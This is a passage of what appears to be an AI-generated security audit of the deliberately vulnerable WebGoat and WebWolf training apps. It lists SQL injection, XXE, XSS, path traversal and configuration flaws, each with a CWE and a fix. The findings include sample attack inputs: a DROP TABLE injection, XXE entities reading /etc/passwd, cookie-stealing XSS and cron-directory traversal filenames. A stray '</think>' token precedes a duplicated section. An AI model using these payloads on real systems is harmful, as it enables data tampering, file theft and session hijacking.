- **Explanation**: The HTTP request parameters `name` and `auth_tan` (bound to `POST /SqlInjection/attack8`) are concatenated directly into the SQL statement and executed with `Statement.executeQuery()`. An attacker can terminate the string literal and append arbitrary SQL, e.g. `name=Smith'--` to bypass the `auth_tan` check, or `name=' OR 1=1--` to dump all rows from `employees` (full confidentiality breach of the table, including credential/TAN data). Impact includes complete read access to the database table and, depending on driver/database capabilities, further data exfiltration. The fix is to use a `PreparedStatement` with bound parameters.

### [HIGH] Second-order SQL injection in access-log INSERT
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
  Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
  statement.executeUpdate(logQuery);
```
- **Explanation**: The `log()` helper builds the `INSERT` by concatenating `action`, which contains the raw, attacker-controlled `name` and `auth_tan` parameters (only single quotes are replaced with double quotes, which does not neutralize the quote character — it merely changes it). An attacker can craft input such as `name=Smith` and `auth_tan=x'); DROP TABLE access_log;--` (or inject a stacked/modified statement depending on the H2/DB configuration) to tamper with the database via the logging path. This is an independent injection sink from the main query and must also use parameterized statements.

### [MEDIUM] Reflected/stored XSS via unencoded query results and exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89-95` (and `:118`)
- **CWE**: CWE-79
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
...
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Database values and raw `SQLException` messages are embedded into HTML output without HTML encoding. Because the SQL injection above lets an attacker control both the data returned by the query and the content of SQL error messages (e.g., by injecting unmatched quotes or type-cast errors that echo back attacker-supplied text), the attacker can inject `<script>` payloads that execute in the browser of anyone viewing the lesson output (stored XSS via rows written to the table, or reflected XSS via error messages). All dynamic content placed into the HTML output should be contextually encoded.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation in user-controlled query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The HTTP request parameters `name` and `auth_tan` (bound via `@RequestParam` on the `/SqlInjection/attack9` endpoint) are concatenated directly into a SQL statement with no parameterization or input validation. An attacker can break out of the string literal and append arbitrary SQL, e.g. submitting `name = ' OR '1'='1` or `name = ' ; --`. Because the statement is executed with `CONCUR_UPDATABLE` inside a transaction that can be committed, the injection is not limited to reads: an attacker can inject an `UPDATE employees SET salary = ...` payload (e.g. `name = x' AND auth_tan = '' ; UPDATE employees SET salary = 99999 WHERE auth_tan = '3SL99A' --`) to modify data in the database. Impact: unauthorized data access and modification of the application's database contents. The fix is to use a `PreparedStatement` with bound parameters for both values.

### [LOW] Reflected SQL exception message in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:86-88`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
```
- **Explanation**: The raw `SQLException` message is returned verbatim in the HTTP response. This leaks internal database details (table names, SQL syntax, driver information) to the attacker, aiding further exploitation of the SQL injection, and the unescaped message is embedded into an HTML fragment, which can result in content injection in the rendered output depending on the client-side rendering. Exception details should be logged server-side and a generic error returned instead.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure Deserialization of Untrusted XML via XStream (Remote Code Execution)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
Contact contact = null;

try {
  if (!StringUtils.isEmpty(payload)) {
    payload =
        payload
            .replace("+", "")
            .replace("\r", "")
            .replace("\n", "")
            .replace("> ", ">")
            .replace(" <", "<");
  }
  contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The user-controlled `payload` request parameter is passed directly to `xstream.fromXML()` without any security framework configured (no `XStream.addPermission(NoTypePermission.NONE)` / allowlist, no `setupDefaultSecurity()`). The string replacements only strip whitespace/`+` characters and do not sanitize the XML content in any meaningful way. XStream versions vulnerable to CVE-2013-7285 (as referenced in the comment at lines 49–50) allow an attacker to submit a crafted XML document that instantiates arbitrary classes on the classpath — e.g., dynamic-proxy-based gadget chains such as `java.lang.ProcessBuilder` via `EventHandler`/`Comparable` proxies — resulting in remote code execution on the server. An attacker simply POSTs a malicious XML payload to `/VulnerableComponents/attack1` to execute arbitrary commands with the privileges of the application. The `ignoreUnknownElements()` call further removes a minor friction without mitigating the gadget-chain attack. Impact is full server compromise.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unencoded user input in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled request parameter `field1` (from `GET /CrossSiteScripting/attack5a`) is concatenated directly into an HTML string that is returned in the response body (`output(cart.toString())`) without any HTML encoding or output sanitization. An attacker can craft a URL such as `?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=<script>alert(document.cookie)</script>&field2=x` and trick a victim into opening it; the injected script executes in the victim's browser in the context of the application origin, enabling session/cookie theft, credential harvesting, or actions performed as the victim. The `XSS_PATTERN` check only detects the exact pattern `<script>console.log(...)</script>` or `<script>alert(...)</script>` and is trivially bypassed (e.g., `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`, or `<script>alert(1)</script>` without the trailing semicolon pattern variations), so it provides no real defense; the input is never actually encoded on output.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in user-supplied comment XML
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(path = "/xxe/blind", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
@ResponseBody
public AttackResult addComment(
    @RequestBody String commentStr, @AuthenticationPrincipal WebGoatUser user) {
  ...
    Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint passes the raw, attacker-controlled request body directly to `comments.parseXml(commentStr, false)`. The `false` flag leaves the XML parser's default configuration in place, meaning DTD processing and external entity resolution are not disabled (no `disallow-doctype-decl`, `http://apache.org/xml/features/disallow-external-entities`, etc.). An attacker can submit a comment containing an external entity definition, e.g. `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///home/user/.webgoat/XXE/username/secret.txt">]><comment><text>&xxe;</text></comment>`, to read arbitrary local files from the server, or use `http://`/`ftp://` entity URLs to perform SSRF against internal services. Because the parsed comment text is reflected back in the comments list, the file contents can also be exfiltrated directly (or blindly via out-of-band callbacks to an attacker-controlled server such as WebWolf). This is exploitable by any authenticated user of the `/xxe/blind` endpoint and results in arbitrary file read and server-side request forgery.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The XML parser is created with default settings; the hardening that disables external DTD/schema resolution (`ACCESS_EXTERNAL_DTD` / `ACCESS_EXTERNAL_SCHEMA` set to `""`) is only applied when the `securityEnabled` flag is `true`, and the code comment ("TODO fix me disabled for now") indicates the flag is expected to be `false` in the vulnerable configuration. When the protection is disabled, an attacker who controls the `xml` string (e.g., by posting a crafted "comment") can supply a document with an external entity declaration such as `<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and reference it inside an element. The parser resolves the entity, allowing the attacker to read local files, perform SSRF against internal services (`http://169.254.169.254/...`), or, depending on the underlying parser, trigger denial-of-service via entity expansion ("billion laughs"). The unmarshalled result is returned to the caller, so exfiltrated file content can be reflected back in the comment list. The fix is to unconditionally set `ACCESS_EXTERNAL_DTD`, `ACCESS_EXTERNAL_SCHEMA` (and ideally also disable DTD support entirely via `xif.setProperty(XMLInputFactory.SUPPORT_DTD, false)`), rather than gating it behind a boolean flag.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection in user-supplied XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
    comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled raw XML body (`@RequestBody String commentStr`) whenever the `Content-Type` header is set to `application/xml`, and passes it directly to `comments.parseXml(...)`. The `false` flag leaves the parser with external entities/DOCTYPE processing enabled (unlike the hardened variant used elsewhere in the application), so an attacker can submit a document such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///">]><comment><text>&xxe;</text></comment>`. The resolved entity content is stored as a comment and returned to the attacker, enabling arbitrary local file disclosure (`file:///etc/passwd`, application configuration files with secrets) and internal SSRF via `http://` entities against internal services. The `checkSolution` logic (checking for directory names in the comment text) confirms the parsed entity content is reflected back in the response.

### [LOW] Verbose exception/stack-trace disclosure in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: On any parsing failure, the full Java stack trace (including internal class names, file system paths, and parser/library versions) is returned to the client in the response output. This information disclosure helps an attacker fingerprint the XML parser and underlying framework, and can leak internal paths, facilitating the XXE exploitation above and other targeted attacks.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts an arbitrary, user-controlled XML document (`@RequestBody String commentStr`) and parses it with external entity processing enabled (the `false` argument passed to `parseXml` disables secure parsing, i.e., DTDs/external entities are permitted). An attacker can submit a crafted XML document containing a DTD with external entities — e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` — to read local files from the server, perform SSRF against internal services, or (via parameter entities, as illustrated by the companion `/xxe/sampledtd` endpoint) exfiltrate file contents out-of-band. The parsed content is then stored via `comments.addComment` and rendered back, enabling both in-band disclosure and stored-XXE against other users who view the comments. The mitigation would be to parse with a hardened `DocumentBuilderFactory` (disable DTDs: `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`).

### [LOW] Verbatim Exception Stack Trace Returned in HTTP Response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:59-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception thrown while parsing the user-supplied XML is caught and its full stack trace is returned in the response body. This leaks internal implementation details — class names, library versions, file system paths, and potentially the content of the injected external entity resolution errors (e.g., `FileNotFoundException` for `file:///etc/passwd` including the partial file content the parser attempted to read) — which an attacker can use to fingerprint the server and refine XXE/file-read attacks.</think>### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts an arbitrary, user-controlled XML document (`@RequestBody String commentStr`) and parses it with external entity processing enabled — the `false` argument passed to `parseXml` disables secure parsing (i.e., DTDs and external entities are permitted). An attacker can submit a crafted XML document containing a DTD with external entities, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`, to read local files from the server, perform SSRF against internal services, or exfiltrate file contents out-of-band via parameter entities (as illustrated by the `/xxe/sampledtd` DTD served by this same class). The parsed content is then stored via `comments.addComment` and rendered back, enabling both in-band disclosure and stored XXE against other users who view the comments. The parser must be hardened (e.g., `disallow-doctype-decl` feature set to `true`).

### [LOW] Verbatim Exception Stack Trace Returned in HTTP Response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:59-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing the user-supplied XML is caught and its full stack trace is embedded in the response body. This leaks internal implementation details — class names, library versions, and file system paths — and, in combination with the XXE above, parser error messages (e.g., `FileNotFoundException` for `file:///etc/passwd`) can reveal partial file contents or confirm successful entity resolution, helping an attacker refine local file disclosure attacks.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22 (also CWE-434)
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The client-supplied `multipartFile.getOriginalFilename()` is used unvalidated as the destination file name. `Path.resolve()` keeps `..` segments, so an attacker (any authenticated user) can craft an upload request with a filename such as `../../../../etc/cron.d/pwn` or `../../../webapps/app/shell.jsp` to write (or, via `Files.deleteIfExists`, delete) arbitrary files outside the per-user upload directory with the privileges of the application. Arbitrary file write commonly escalates to remote code execution (e.g., overwriting configuration files, cron jobs, or application resources). The filename must be normalized/validated to ensure the resolved path stays within `destinationDir` (e.g., compare against `destinationDir.toPath().normalize().startsWith(...)`).

### [LOW] File server filesystem location disclosed via unauthenticated-style endpoint
- **File`: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: This endpoint returns the server's configured filesystem path (`webwolf.fileserver.location`) to any caller. Combined with the path traversal above, it gives an attacker exact knowledge of the base directory needed to compute relative `../` sequences for writing files to sensitive locations. It also leaks internal server configuration on its own.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Stored XSS via serving user-uploaded files from `/files/**` without content-type restrictions
- **File**: `src/main/java/org/owasp/webwolf/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-434
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: This handler exposes the entire file-server directory (the same directory created by `createDirectory()` and populated by WebWolf's file-upload functionality) as static resources under `/files/**`. Files are served verbatim by Spring's `ResourceHttpRequestHandler` with no restriction on file type, no `Content-Disposition: attachment` header, and no content sanitization. Any user who can upload a file to the file server can upload an HTML (or SVG) file containing JavaScript and then get it executed in the WebWolf origin by luring a victim (e.g., another user or an authenticated session) to `/files/<malicious>.html`. Because the file is served same-origin, the injected script can read the victim's WebWolf session content (e.g., the "stolen mail/requests" feature WebWolf provides), making this a stored XSS / unrestricted-content-serving weakness. Mitigations would include forcing `Content-Disposition: attachment` and a safe `Content-Type` (e.g., `application/octet-stream`) for all served uploads, or serving uploads from a separate unauthenticated, cookie-less origin.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Use of NoOpPasswordEncoder — passwords stored/compared in plaintext
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-261 (Improper Handling of Password), CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — passwords are matched as raw strings. Any user account password is effectively stored in plaintext in the backing user store, and any database read, backup leak, or log exposure directly compromises all credentials. Spring Security explicitly deprecates this encoder and logs a warning at startup. An attacker with read access to the user store (e.g., via SQL injection elsewhere, a leaked backup, or a misconfigured DB) obtains every user's password with no cracking effort. A proper adaptive hash such as `BCryptPasswordEncoder` or `DelegatingPasswordEncoder` should be used.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application, including state-changing authenticated endpoints. Since the app relies on a session cookie (`WEBWOLFSESSION`, see the logout config on line 61), an attacker can host a page that submits a form or issues a `fetch`/XHR request to any authenticated endpoint (e.g., password change, user-specific actions under `/anyRequest().authenticated()`) using the victim's browser session. With no CSRF token and no `SameSite` enforcement shown in the config, these cross-site requests succeed. Note that the `permitAll` on `POST /files` and `/requests` (line 44) means even unauthenticated cross-site writes are accepted, compounding the issue.

### [MEDIUM] Unauthenticated file upload endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-862 (Missing Authorization), CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```java
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: `POST /files` is reachable without any authentication. Any anonymous attacker can upload arbitrary files to the server's storage. Combined with the `GET /files/**` and `GET /fileupload/**` `permitAll` rules (lines 37-43), uploaded content is also retrievable without authentication, turning the host into an open file drop for malware hosting, phishing payload distribution, or storage-exhaustion denial of service. If the upload handler does not sanitize filenames/types (not visible in this file), this may additionally enable overwriting files or hosting attacker-controlled content on a trusted origin.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Actuator env and configprops endpoints exposed with full details
- **File**: `src/main/resources/application-webgoat.properties:81-82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are web-exposed. These endpoints return the full application configuration, including resolved property values such as the database connection URL (`spring.datasource.url`), the keystore password (`server.ssl.key-store-password`), and the OAuth client secret (`spring.security.oauth2.client.registration.github.client-secret`). Any attacker who can reach the actuator endpoints (e.g., if Spring Security does not restrict `/actuator/*`, which is not configured in this file) can harvest configuration and credentials. Even with Spring Boot's default key sanitization, the combination of `show-details=always` and broad endpoint exposure leaks internal infrastructure details useful for further attacks.

### [LOW] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Forcing stack trace inclusion in every error response discloses internal class names, package structure, file paths, and potentially sensitive data caught in exception messages (e.g., SQL fragments, parameter values). An attacker can use this to fingerprint the exact framework versions and libraries in use and to identify injection points, aiding exploitation of other vulnerabilities.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the trivially guessable value `password`. Since the bundled keystore (`classpath:goatkeystore.pkcs12`, line 13) ships with the application, anyone with access to the artifact can extract the private key using this well-known password. If TLS is enabled (line 16) without overriding the environment variable, the server's TLS private key is effectively public, enabling impersonation of the service.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `login` endpoint is hardcoded in JavaScript that is delivered to the browser. Any user can view the page source (or the bundled JS) and read the plaintext credential for user `Jerry`. Because this code ships to every client, the secret is effectively public, allowing anyone to authenticate directly against `JWT/refresh/login` as that user and obtain valid access and refresh tokens (see lines 13–14), bypassing authentication entirely. Secrets must never be embedded in client-side code; authentication should rely on server-validated credentials entered by the user, not embedded constants.

### [MEDIUM] Session tokens stored in localStorage, exposed to XSS-based token theft
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running in the page origin. Any XSS vulnerability (or compromised third-party script) on the site can read `localStorage.getItem('access_token')` and `localStorage.getItem('refresh_token')` and exfiltrate them, letting the attacker impersonate the user until the tokens expire — including minting new access tokens via the refresh endpoint. Tokens should be kept in memory or in `HttpOnly`, `Secure`, `SameSite` cookies instead.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [MEDIUM] DOM-based XSS via unsanitized HTML injection of server response in `renderFeedback`/`renderOutput`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)

},
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `feedback` and `output` fields of the AJAX response (see `onSuccessResponse`, lines 120-121) are inserted into the DOM with jQuery `.html()`, which parses and executes HTML/JavaScript. In WebGoat, lesson output frequently echoes user-supplied attack parameters back to the page (e.g., profile fields, comment boards, reflected values), so a payload such as `<img src=x onerror=alert(document.cookie)>` submitted to an assignment endpoint is rendered as live markup in the victim's session. The accompanying `removeSlashesFromJSON` helper (line 168, `str.replace(/\\(.)/g, "$1")`) actively strips backslash escapes, so any server-side escaping such as `\u003c` or `\x3c` for `<` is undone before injection, defeating the only mitigation. Result: stored/reflected XSS in the authenticated user's session, usable for session hijacking or forcing further attack requests with the user's CSRF token/cookies.

### [LOW] DOM-based XSS sink in `showTestParam` using `.html()` on unvalidated parameter
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:215-217`
- **CWE**: CWE-79
- **Evidence**:
```js
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: The method injects an unvalidated, unencoded `param` into the lesson content area via `.html()`. Any code path that invokes `showTestParam` with a value derived from the URL fragment, query string, or postMessage would yield arbitrary JavaScript execution in the application origin. Reachability depends on other modules calling this "test" helper, so impact is limited, but the sink itself performs no sanitization and should use `.text()` instead.
